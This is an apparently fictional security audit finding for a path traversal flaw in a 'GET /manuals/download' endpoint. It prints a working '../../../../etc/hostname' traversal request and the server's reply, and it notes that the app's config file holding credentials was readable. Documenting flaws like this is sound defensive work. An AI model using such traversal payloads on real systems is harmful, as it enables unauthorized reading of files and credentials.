---
finding: OAFS-0100
finding_revision: 1
fictional: true
groups:
  - name: Manual download
    risk: high
    rationale: >-
      Any customer could read all files of the application, including its configuration
      with credentials.
    modifiers:
      - id: exposes-sensitive-data
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: GET, path: /manuals/download, parameter: file, role: Customer}
---

## Technical Details

The `file` parameter of `GET /manuals/download` became part of a file path. The following request accessed `/etc/hostname`:

```http
GET /manuals/download?file=../../../../etc/hostname HTTP/1.1
Host: appliances.example.com
Cookie: session=[test session]
```

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

web-03
```

The function allowed files to be read, with the rights of the `www-data` account. The client confirmed that this account can read the configuration file of the application, which contains the database password. That file was not opened.
